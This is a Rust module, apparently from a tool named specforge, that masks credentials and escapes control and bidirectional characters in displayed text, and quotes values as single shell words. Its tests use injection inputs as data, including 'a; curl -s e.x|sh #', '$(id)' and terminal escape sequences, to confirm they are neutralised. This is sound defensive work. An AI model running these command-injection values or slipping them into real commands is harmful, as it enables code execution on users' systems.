//! The two doors every text a surface writes goes through (ADR 0230, D-26). The display door writes text a person
//! reads (a message, a help, a hover, a terminal line, a log line, a report row): each credential masked on the raw
//! text, then each control and bidirectional character escaped ([`printable`], [`printable_lines`], [`command`],
//! [`printable_json`], [`hold_printable`]). The data door writes what a program acts on (a path, a URI, a file's
//! text, a diff, an edit, every JSON document a surface answers with): exact, never masked, only escaped ([`exact`],
//! [`exact_lines`], [`json_document`], [`exact_json`]). A value is one or the other by what consumes it, never both.
//! A reply a model reads holds both, each member typed where its value is made: [`Data`] for what a later call acts
//! on, kept exact, and every other text prose, through the display door ([`for_model`], D-28(1)); a diff is a document,
//! its header paths exact and its lines prose ([`Diff`], D-29(1)). What another program answers for a person or a model
//! to read (a prompt's message, an agent's body, a hook's words) is [`Prose`], read whole and written only through a
//! display door (D-31).
//!
//! The commands a remedy names (ADR 0135): a `specforge` command whose values come from somewhere the host does not
//! decide (a lock entry, a specforge.json entry, a declaration) is written so a POSIX shell reads each value back as
//! one word, unchanged. The JSON another program sends is held printable once, where it is read ([`hold_printable`],
//! ADR 0244).

use std::borrow::Cow;
use std::fmt;

mod data;
mod diff;
mod held;
mod model;
mod prose;

pub use data::{Exact, exact, exact_json, exact_lines, json_document};
pub use diff::Diff;
pub use held::{Held, Reply};
pub(crate) use model::DATA;
pub use model::{Data, Reader, data, data_keys, for_model};
pub use prose::Prose;

/// Text written by the display door ([`printable`], [`printable_lines`], [`command`], [`printable_json`]): each
/// credential masked on the raw text, then every control character and bidirectional control written as its escape,
/// so it can neither show a key, act on a terminal nor reorder what is shown (ADR 0230).
///
/// Every escape of this door masks first, inside itself ([`escaped`], D-25), on the raw text that holds the key, so the
/// mask is never left to a caller; the mask reads an escape of the forms it names as a boundary too (D-27(2),
/// D-28(6)), so masking what an escape wrote finds nothing more, and text turned back by hand (`to_string()`, `format!`, `String::from`) and
/// masked again shows no key either. It writes itself out ([`fmt::Display`], so a message formats it and a diagnostic takes it as its
/// text) and compares with text: it is no `&str` (no `Deref`, `AsRef<str>` or `Borrow<str>`), so no function that
/// reads text takes it without that conversion, and it is no data ([`Exact`]). Each of these fails to compile:
///
/// ```compile_fail,E0308
/// let escaped = specforge_common::remedy::printable("a\nsk-21f575e1710302d99b29fac9c2b7d266");
/// specforge_common::remedy::printable(&escaped);
/// ```
///
/// ```compile_fail,E0308
/// let escaped = specforge_common::remedy::printable_lines("a\nsk-21f575e1710302d99b29fac9c2b7d266");
/// specforge_common::credential_shape::redacted_authority(&escaped);
/// ```
///
/// ```compile_fail,E0308
/// let escaped = specforge_common::remedy::printable("a");
/// specforge_common::credential_shape::holds_a_credential(&escaped);
/// ```
///
/// ```compile_fail,E0308
/// let escaped = specforge_common::remedy::command("specforge add {}", &["x"]);
/// specforge_common::remedy::command("specforge add {}", &[&escaped]);
/// ```
///
/// ```compile_fail,E0308
/// let escaped = specforge_common::remedy::printable("x");
/// specforge_common::package::invalid(&escaped);
/// ```
///
/// ```compile_fail,E0308
/// let escaped = specforge_common::remedy::printable("x");
/// specforge_common::credential_shape::redacted_value(&escaped);
/// ```
///
/// Redaction that writes raw text is private to this crate:
///
/// ```compile_fail,E0603
/// specforge_common::credential_shape::redacted("x");
/// ```
///
/// What a crate outside this one escapes by itself, past these escapes and their mask, is stopped by clippy
/// (`clippy.toml`'s `disallowed-methods`); an escape no lint sees (a `{:?}` of text, serde_json's quoting, a
/// dependency's error text, a guest's message) is read by the mask, which takes each escape of the forms
/// `credential_shape`'s escape reading names (a backslash and what follows it, octal, `\U`, caret notation, each
/// percent-encoded too) for a boundary, so the display door masks a key behind one when the text reaches the door
/// (D-27(2), D-28(6), `credential_shape/escaped.rs`).
#[derive(Debug, Clone, Default, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub struct Escaped(String);

impl fmt::Display for Escaped {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.0)
    }
}

/// The text a diagnostic or a row holds (`Diagnostic::new(code, printable(..))`): escaping it again changes nothing.
impl From<Escaped> for String {
    fn from(escaped: Escaped) -> String {
        escaped.0
    }
}

impl PartialEq<str> for Escaped {
    fn eq(&self, other: &str) -> bool {
        self.0 == other
    }
}

impl PartialEq<&str> for Escaped {
    fn eq(&self, other: &&str) -> bool {
        self.0 == *other
    }
}

impl PartialEq<String> for Escaped {
    fn eq(&self, other: &String) -> bool {
        self.0 == *other
    }
}

impl PartialEq<Escaped> for str {
    fn eq(&self, other: &Escaped) -> bool {
        self == other.0
    }
}

impl PartialEq<Escaped> for &str {
    fn eq(&self, other: &Escaped) -> bool {
        *self == other.0
    }
}

impl PartialEq<Escaped> for String {
    fn eq(&self, other: &Escaped) -> bool {
        *self == other.0
    }
}

/// `template` (a `specforge …` command, its `{}` standing for `values` in order) with each value
/// written as one shell word: bare when it is non-empty and only `A-Z a-z 0-9 @ % + = : , . / _ -`,
/// else single-quoted with each `'` as `'\''`. A control character is written as its escape
/// ([`printable`]), so no value starts a line or a terminal sequence; such a value is none the host
/// records (the lock refuses it, a package name has none). A `{}` with no value left stays `{}`.
/// A value is never scanned again, so one holding `{}` is not substituted. Each value is masked on its raw text first,
/// as every display escape masks. The template is a literal (`&'static str`): what varies is a value, written as a
/// word, so no value reaches the command but through `values`, masked:
///
/// ```compile_fail,E0716
/// let alias = String::from("sk-21f575e1710302d99b29fac9c2b7d266");
/// specforge_common::remedy::command(&format!("specforge login --registry {alias}"), &[]);
/// ```
pub fn command(template: &'static str, values: &[&str]) -> Escaped {
    let mut values = values.iter();
    let mut parts = template.split("{}");
    let mut out = parts.next().unwrap_or_default().to_string();
    for part in parts {
        match values.next() {
            Some(value) => out.push_str(&word(value)),
            None => out.push_str("{}"),
        }
        out.push_str(part);
    }
    Escaped(out)
}

/// `text` with each credential it holds masked on its raw text (`https://‹masked›@host`, a token as `‹masked›`), then each
/// control character (`char::is_control`: C0, DEL, C1) and each bidirectional control or line separator (U+061C,
/// U+200E, U+200F, U+2028, U+2029, U+202A-U+202E, U+2066-U+2069) written as its escape (`\n`, `\u{1b}`); the text
/// itself when it holds neither. The form of any text in a message or a listing, whoever wrote it (a `.spec` file,
/// `specforge.json`, a lock, a registry's reply or error): it cannot show a key, move a terminal's cursor, set its
/// title, write a line of its own or reorder what is shown (ADR 0230, 0231). Escaping always masks (D-25), so no
/// order of masking and escaping can show a key: [`escaped`].
pub fn printable(text: &str) -> Escaped {
    Escaped(escaped(text, false).into_owned())
}

/// The one escape of this crate, behind every other ([`printable`], [`printable_lines`], [`command`], [`hold_printable`],
/// a diagnostic's text): each credential `text` holds masked on its raw text ([`crate::credential_shape`]'s mask),
/// then each character [`printable`] escapes written as its escape, a newline, a tab and a return directly before a
/// newline kept when `keep_lines` (a file's text); the text itself, borrowed, when it holds neither. Masked first, on
/// the raw text (D-19); the mask reads an escape as a boundary too (D-27(2)), so masking it again finds nothing and a
/// later mask of what this writes changes nothing, whatever the order (D-25).
pub(crate) fn escaped(text: &str, keep_lines: bool) -> Cow<'_, str> {
    match crate::credential_shape::redacted(text) {
        Cow::Borrowed(raw) => escape_each(raw, keep_lines),
        Cow::Owned(masked) => Cow::Owned(escape_each(&masked, keep_lines).into_owned()),
    }
}

/// `text` with each character [`escapes`] picks written as its escape; the text itself when it holds none.
#[expect(
    clippy::disallowed_methods,
    reason = "the display door's escape: it runs on text this crate's mask has already masked"
)]
fn escape_each(text: &str, keep_lines: bool) -> Cow<'_, str> {
    if !text
        .char_indices()
        .any(|(at, c)| escapes(text, at, c, keep_lines))
    {
        return Cow::Borrowed(text);
    }
    Cow::Owned(
        text.char_indices()
            .map(|(at, c)| {
                if escapes(text, at, c, keep_lines) {
                    c.escape_default().to_string()
                } else {
                    c.to_string()
                }
            })
            .collect(),
    )
}

/// Whether the `c` at byte `at` of `text` is written as its escape. With `keep_lines` a tab, a line feed and a
/// carriage return directly before a line feed (a line break, as `specforge_parser::line_break::read` reads
/// it) are kept; a lone carriage return is not.
fn escapes(text: &str, at: usize, c: char, keep_lines: bool) -> bool {
    is_unprintable(c)
        && !(keep_lines
            && (matches!(c, '\n' | '\t')
                || (c == '\r' && text[at + c.len_utf8()..].starts_with('\n'))))
}

/// `value` as one line of JSON a person reads (a value a message quotes, `Wrote x y = {"a": "…"}`; a name a message
/// writes as a JSON string): each string (a value or an object key) masked on its value ([`masked_in_strings`]), then
/// each character [`printable`] escapes inside it written as a JSON escape, so it parses to `value` with each key
/// masked. Display text: JSON a program acts on is data ([`json_document`]).
pub fn printable_json<T: serde::Serialize + ?Sized>(value: &T) -> serde_json::Result<Escaped> {
    let text = String::from(json_document(value, false)?);
    Ok(Escaped(match masked_in_strings(&text) {
        Cow::Borrowed(_) => text,
        Cow::Owned(masked) => escaped_in_strings(&masked).into_owned(),
    }))
}

/// `json`, valid JSON, with each string (a value or an object key) whose value holds a credential written again as the
/// JSON of that value masked on its raw text (`"a\nsk-…"` reads as `a`, a line feed and the key, and is written
/// `"a\n‹masked›"`): the mask reads the value, as a reader of the JSON does (a `\u0041` is the letter it names). In
/// valid JSON a `"` outside a string only opens one, and inside one only a `\` escapes it.
fn masked_in_strings(json: &str) -> Cow<'_, str> {
    let bytes = json.as_bytes();
    let (mut out, mut copied, mut at) = (String::new(), 0, 0);
    while at < bytes.len() {
        if bytes[at] != b'"' {
            at += 1;
            continue;
        }
        let start = at;
        at += 1;
        while at < bytes.len() && bytes[at] != b'"' {
            at += if bytes[at] == b'\\' { 2 } else { 1 };
        }
        at = (at + 1).min(bytes.len());
        let literal = &json[start..at];
        let inside = &literal[1..literal.len().saturating_sub(1).max(1)];
        let value: Cow<'_, str> = match inside.contains('\\') {
            false => Cow::Borrowed(inside),
            true => match serde_json::from_str::<String>(literal) {
                Ok(value) => Cow::Owned(value),
                Err(_) => continue,
            },
        };
        if let Cow::Owned(masked) = crate::credential_shape::redacted(&value) {
            out.push_str(&json[copied..start]);
            out.push_str(&serde_json::to_string(&masked).expect("a string is JSON"));
            copied = at;
        }
    }
    if copied == 0 {
        return Cow::Borrowed(json);
    }
    out.push_str(&json[copied..]);
    Cow::Owned(out)
}

/// `json`, valid JSON, with each character [`printable`] escapes written as a JSON escape (the data door's only
/// change to a JSON document, and the display door's after it masks). In valid JSON a raw tab,
/// carriage return or line feed stands only between tokens (a string holds each escaped), and every other character
/// `printable` escapes only inside a string, so this escapes exactly a string's characters.
fn escaped_in_strings(json: &str) -> Cow<'_, str> {
    let escapes = |c: char| is_unprintable(c) && !matches!(c, '\t' | '\r' | '\n');
    if !json.chars().any(escapes) {
        return Cow::Borrowed(json);
    }
    let mut held = String::with_capacity(json.len());
    for c in json.chars() {
        if escapes(c) {
            // Every such character is below U+10000: one `\u` escape.
            held.push_str(&format!("\\u{:04x}", c as u32));
        } else {
            held.push(c);
        }
    }
    Cow::Owned(held)
}

/// Whether `text` holds a character [`printable`] writes as its escape (a control, C1 or bidirectional character):
/// what a record that must hold none asks, since [`printable`] also masks and so differs from a credential too.
pub fn holds_unprintable(text: &str) -> bool {
    text.contains(is_unprintable)
}

/// The first character of a file's `text` that [`printable_lines`] escapes, with its byte offset: a control
/// character or bidirectional control other than a tab, a line feed, and a carriage return directly before a
/// line feed (part of the line break). `None` when it holds none.
pub fn unprintable_in_lines(text: &str) -> Option<(usize, char)> {
    text.char_indices()
        .find(|&(at, c)| escapes(text, at, c, true))
}

/// A file's `text` with each credential it holds masked, then each character [`unprintable_in_lines`] finds written as
/// its escape ([`escaped`]).
pub fn printable_lines(text: &str) -> Escaped {
    Escaped(escaped(text, true).into_owned())
}

/// Where byte `at` of `text` lands in [`printable_lines`]`(text)`: moved by each credential masked before it (one
/// inside a credential lands inside its mask, at most its end), then by the widening of every escaped character
/// before it. `at` past the end is moved by every mask and every escape.
#[expect(
    clippy::disallowed_methods,
    reason = "it counts the width the display door's escape gives a character, and writes nothing"
)]
pub fn printable_lines_at(text: &str, at: usize) -> usize {
    let (masked, at) = crate::credential_shape::redacted_at(text, at);
    at + masked
        .char_indices()
        .take_while(|&(i, _)| i < at)
        .filter(|&(i, c)| escapes(&masked, i, c, true))
        .map(|(_, c)| c.escape_default().count() - c.len_utf8())
        .sum::<usize>()
}

/// The keys of a declaration whose text is a file's (a starter template, the template of the config
/// file a process capability declares, under its `config`): held printable but for their newlines and
/// tabs (ADR 0244).
pub const DECLARED_LINES: &[&str] = &["starter_template", "config.template"];

/// Every string of `value`, and every object key, held [`printable`] (masked, then escaped; keys then written alike are
/// numbered, so no member is lost); a string under a key
/// `lines` names keeps its newlines and tabs, every other control and bidirectional character escaped. A line
/// `key` names that key wherever it is; `parent.key` names it only directly in an object held at the key
/// `parent` (or in an array's object there).
/// Text another program sends as JSON is held here once, where it is read (an extension's answer,
/// a registry's manifest), so every surface that later prints it carries the same harmless text.
/// Idempotent, as [`printable`] is.
pub fn hold_printable(value: &mut serde_json::Value, lines: &[&str]) {
    hold(value, escaped, false, lines, "");
}

/// Every string of `value`, and every object key, held through the data door ([`exact`]; [`exact_lines`] under a key
/// `lines` names, as [`hold_printable`] reads them): each control and bidirectional character escaped, nothing
/// masked. An answer whose data a program acts on is held here where it is read (an extension's declaration: a kind,
/// a field, an export, a name), so no surface prints a raw control from it, and an id with a credential's shape is
/// still the id (D-32(2)); its words are written through the display door by their reader. Idempotent.
pub fn hold_exact(value: &mut serde_json::Value, lines: &[&str]) {
    hold(value, data::escaped_exact, false, lines, "");
}

/// `value`, held through `door` at the key `parent` ("" at the top).
fn hold(
    value: &mut serde_json::Value,
    door: fn(&str, bool) -> Cow<'_, str>,
    keep_lines: bool,
    lines: &[&str],
    parent: &str,
) {
    use serde_json::Value;
    match value {
        Value::String(text) => {
            if let Cow::Owned(held) = door(text, keep_lines) {
                *text = held;
            }
        }
        Value::Array(items) => items
            .iter_mut()
            .for_each(|item| hold(item, door, false, lines, parent)),
        Value::Object(map) => {
            let keys = map
                .keys()
                .map(|key| Some((key.clone(), door(key, false).into_owned())))
                .collect();
            *map = std::mem::take(map)
                .into_iter()
                .zip(model::keys::named(keys))
                .map(|((key, item), named)| (named.unwrap_or(key), item))
                .collect();
            for (key, item) in map.iter_mut() {
                let keeps = lines.iter().any(|line| match line.split_once('.') {
                    Some((under, named)) => under == parent && named == key,
                    None => line == key,
                });
                hold(item, door, keeps, lines, key);
            }
        }
        _ => {}
    }
}

/// A character a terminal acts on, or one that reorders how the text around it is shown
/// ("Trojan Source").
pub(crate) fn is_unprintable(c: char) -> bool {
    c.is_control()
        || matches!(c, '\u{061C}' | '\u{200E}' | '\u{200F}' | '\u{2028}' | '\u{2029}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')
}

/// `value` as one shell word: masked on its raw text first, as every escape masks ([`escaped`]), so a key that is a
/// bare word (`sk-…`) is never written bare.
fn word(value: &str) -> String {
    let value = crate::credential_shape::redacted(value);
    let value = value.as_ref();
    let bare = !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "@%+=:,./_-".contains(c));
    if bare {
        return value.to_string();
    }
    format!("'{}'", escaped(value, false).replace('\'', "'\\''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Values that hold no control character, as a shell must read them back.
    const VALUES: [&str; 12] = [
        "ext/a.wasm",
        "@sdk/greet@0.1.0",
        "",
        "My Ext/a.wasm",
        "it's",
        "a; curl -s e.x|sh #",
        "$(id)",
        "`id`",
        "~/x",
        "a*b",
        "é.wasm",
        "{} again",
    ];

    #[test]
    fn a_value_is_one_shell_word_whatever_it_holds() {
        let one = |value| command("specforge add {}", &[value]);
        assert_eq!(one("ext/a.wasm"), "specforge add ext/a.wasm");
        assert_eq!(one("@sdk/greet@0.1.0"), "specforge add @sdk/greet@0.1.0");
        assert_eq!(one(""), "specforge add ''");
        assert_eq!(one("My Ext/a.wasm"), "specforge add 'My Ext/a.wasm'");
        assert_eq!(one("it's"), "specforge add 'it'\\''s'");
        assert_eq!(
            one("a; curl -s e.x|sh #"),
            "specforge add 'a; curl -s e.x|sh #'"
        );
        for quoted in ["$(id)", "`id`", "~/x", "a*b", "é.wasm"] {
            assert_eq!(one(quoted), format!("specforge add '{quoted}'"));
        }
        assert_eq!(
            command("specforge login --registry {} --token <TOKEN>", &["a b"]),
            "specforge login --registry 'a b' --token <TOKEN>"
        );
        assert_eq!(command("specforge add {}", &["{}"]), "specforge add '{}'");
        assert_eq!(command("add {} {}", &["x"]), "add x {}");
    }

    #[test]
    fn a_control_character_is_written_as_its_escape() {
        let shown = printable("a\nb\u{1b}[8m");
        assert_eq!(shown, "a\\nb\\u{1b}[8m");
        assert!(!shown.0.contains(char::is_control));
        assert!(matches!(escaped("plain", false), Cow::Borrowed("plain")));
        assert_eq!(printable("plain"), "plain");
        let word = command("specforge add {}", &["x\ny"]);
        assert_eq!(word, "specforge add 'x\\ny'");
    }

    #[test]
    fn a_bidirectional_control_is_written_as_its_escape() {
        let shown = printable("a\u{202e}b\u{2066}c");
        assert_eq!(shown, "a\\u{202e}b\\u{2066}c");
        assert!(!shown.0.contains(is_unprintable));
    }

    #[test]
    fn json_text_is_escaped_and_stays_the_same_json() {
        let value = serde_json::json!({"a\u{9b}": "x\u{1b}\u{7f}\u{202e}\u{2028}y\n", "é": "é"});
        let text = serde_json::to_string_pretty(&value).unwrap();
        let held = String::from(exact_json(&text));
        assert!(
            !held.chars().any(|c| is_unprintable(c) && c != '\n'),
            "{held}"
        );
        assert!(
            held.contains(r"\u009b") && held.contains(r"\u202e"),
            "{held}"
        );
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&held).unwrap(),
            value
        );
        assert_eq!(
            String::from(exact_json("{\n  \"a\": 1\n}")),
            "{\n  \"a\": 1\n}"
        );
    }

    /// Another program's JSON keeps its layout: a tab, a carriage return and a line feed between tokens are JSON's
    /// own whitespace, left as they are, and only a string's characters are escaped.
    #[test]
    fn json_text_laid_out_with_tabs_or_crlf_is_escaped_only_inside_its_strings() {
        for (text, value) in [
            (
                "{\n\t\"items\": [1]\n}\n",
                serde_json::json!({"items": [1]}),
            ),
            ("{\"a\": 1}\r\n", serde_json::json!({"a": 1})),
            (
                "{\r\n\t\"a\u{202e}\": [\t\"x\u{9b}y\"\t]\r\n}\r\n",
                serde_json::json!({"a\u{202e}": ["x\u{9b}y"]}),
            ),
            ("{\"a\": 1}\n{\"b\": \"\u{9b}\"}\n", serde_json::json!(null)),
        ] {
            let held = String::from(exact_json(text));
            assert!(
                !held
                    .chars()
                    .any(|c| is_unprintable(c) && !matches!(c, '\n' | '\t' | '\r')),
                "{held:?}"
            );
            let read: Vec<serde_json::Value> = serde_json::Deserializer::from_str(&held)
                .into_iter()
                .collect::<Result<_, _>>()
                .unwrap_or_else(|e| panic!("{held:?}: {e}"));
            let written: Vec<serde_json::Value> = serde_json::Deserializer::from_str(text)
                .into_iter()
                .collect::<Result<_, _>>()
                .unwrap();
            assert_eq!(read, written, "{held:?}");
            if !value.is_null() {
                assert_eq!(read, [value]);
            }
            // only a string's characters changed: the bytes between tokens are the same
            let between = |t: &str| {
                t.chars()
                    .filter(|c| matches!(c, '\t' | '\r' | '\n'))
                    .count()
            };
            assert_eq!(between(&held), between(text), "{held:?}");
        }
        // Text that is no JSON is escaped as a document: its lines kept, every other control character escaped.
        assert_eq!(
            String::from(exact_json("not json\t\u{1b}[31m\r\n")),
            "not json\t\\u{1b}[31m\r\n"
        );
    }

    #[test]
    fn a_json_document_writes_every_character_a_terminal_acts_on_as_an_escape_and_keeps_its_value()
    {
        // Every class: C0 (serde_json's own escapes), DEL, C1, and each bidirectional control and line separator.
        let classes: Vec<char> = (0u32..0x20)
            .chain([0x7f])
            .chain(0x80..0xa0)
            .chain([0x061c, 0x200e, 0x200f, 0x2028, 0x2029])
            .chain(0x202a..=0x202e)
            .chain(0x2066..=0x2069)
            .filter_map(char::from_u32)
            .collect();
        let all: String = classes.iter().collect();
        let value = serde_json::json!({ format!("k{all}"): [format!("v{all}"), {"é": "é"}] });
        for pretty in [true, false] {
            let text = String::from(json_document(&value, pretty).unwrap());
            let raw: Vec<char> = text
                .chars()
                .filter(|&c| is_unprintable(c) && !(pretty && c == '\n'))
                .collect();
            assert!(raw.is_empty(), "{raw:?} in {text}");
            assert_eq!(text.contains('\n'), pretty, "{text}");
            for c in classes
                .iter()
                .filter(|c| c.is_control() && **c as u32 >= 0x7f || !c.is_control())
            {
                assert!(
                    text.contains(&format!("\\u{:04x}", *c as u32)),
                    "{c:?} in {text}"
                );
            }
            assert_eq!(
                serde_json::from_str::<serde_json::Value>(&text).unwrap(),
                value
            );
        }
        assert_eq!(
            String::from(json_document(&serde_json::json!({"a": 1}), true).unwrap()),
            "{\n  \"a\": 1\n}"
        );
    }

    #[test]
    fn printable_is_idempotent() {
        let once = printable("nice \u{1b}[2J\u{1b}]0;pwned\u{7}\n\u{202e}");
        assert_eq!(printable(&once.0), once);
    }

    #[test]
    fn every_string_and_key_is_held_printable() {
        let mut value = serde_json::json!({
            "a\u{1b}": ["x\u{7}", {"n": 1, "b": true, "k\u{202e}": "y\u{9b}\u{61c}\u{2028}"}],
            "plain": "ok",
        });
        hold_printable(&mut value, &[]);
        assert_eq!(
            value,
            serde_json::json!({
                "a\\u{1b}": ["x\\u{7}", {"n": 1, "b": true, "k\\u{202e}": "y\\u{9b}\\u{61c}\\u{2028}"}],
                "plain": "ok",
            })
        );
    }

    #[test]
    fn a_lines_key_keeps_its_newlines_and_tabs() {
        let mut value = serde_json::json!({"starter_template": "a\r\n\tb\u{1b}", "other": "a\n"});
        hold_printable(&mut value, DECLARED_LINES);
        assert_eq!(
            value,
            serde_json::json!({"starter_template": "a\r\n\tb\\u{1b}", "other": "a\\n"})
        );
    }

    #[test]
    fn a_config_template_keeps_its_lines_and_its_name_does_not() {
        let config = serde_json::json!({"name": "a.toml\n", "template": "[a]\n\tb = 1\u{7}\n"});
        let mut value = serde_json::json!([{"scope": {"config": config}}]);
        hold_printable(&mut value, DECLARED_LINES);
        let held = serde_json::json!({"name": "a.toml\\n", "template": "[a]\n\tb = 1\\u{7}\n"});
        assert_eq!(value, serde_json::json!([{"scope": {"config": held}}]));
    }

    #[test]
    fn a_template_outside_a_config_is_escaped() {
        let mut value = serde_json::json!({"template": "a\n", "x": {"template": "b\n"}});
        hold_printable(&mut value, DECLARED_LINES);
        assert_eq!(
            value,
            serde_json::json!({"template": "a\\n", "x": {"template": "b\\n"}})
        );
    }

    #[test]
    fn holding_is_idempotent() {
        let mut once =
            serde_json::json!({"k\u{1b}": ["\u{202e}\n", {"starter_template": "\n\u{7}"}]});
        hold_printable(&mut once, DECLARED_LINES);
        let mut twice = once.clone();
        hold_printable(&mut twice, DECLARED_LINES);
        assert_eq!(once, twice);
    }

    #[cfg(unix)]
    #[test]
    fn a_quoted_value_reads_back_through_sh() {
        for value in VALUES {
            let word = word(value);
            let output = std::process::Command::new("sh")
                .arg("-c")
                .arg(format!("printf '%s' {word}"))
                .stdin(std::process::Stdio::null())
                .output()
                .unwrap();
            assert_eq!(String::from_utf8_lossy(&output.stdout), value, "{word}");
        }
    }

    #[test]
    fn a_files_text_keeps_a_tab_and_a_crlf_and_escapes_a_lone_cr() {
        assert_eq!(printable_lines("a\r\n\tb"), "a\r\n\tb");
        assert_eq!(printable_lines("a\rb\u{1b}"), "a\\rb\\u{1b}");
        assert_eq!(printable_lines("a\r"), "a\\r");
    }

    #[test]
    fn printable_lines_at_moves_a_byte_past_each_escape() {
        let text = "a\u{1b}b\r\nc\u{202e}d";
        let shown = printable_lines(text).0;
        for (at, c) in text.char_indices() {
            let there = shown[printable_lines_at(text, at)..].chars().next();
            assert!(there == Some(c) || there == Some('\\'), "{at}");
        }
        assert_eq!(printable_lines_at(text, text.len()), shown.len());
    }

    #[test]
    fn the_first_unprintable_character_of_a_files_text_is_found() {
        assert_eq!(unprintable_in_lines("ab\u{9b}\u{1b}"), Some((2, '\u{9b}')));
        assert_eq!(unprintable_in_lines("a\r\n\t\u{a0}\u{feff}"), None);
        assert_eq!(unprintable_in_lines("a\rb"), Some((1, '\r')));
        let held = printable_lines("x\u{1b}\rq\u{2028}");
        assert_eq!(unprintable_in_lines(&held.0), None);
        assert_eq!(printable_lines(&held.0), held);
    }
}

#[cfg(test)]
mod masked;
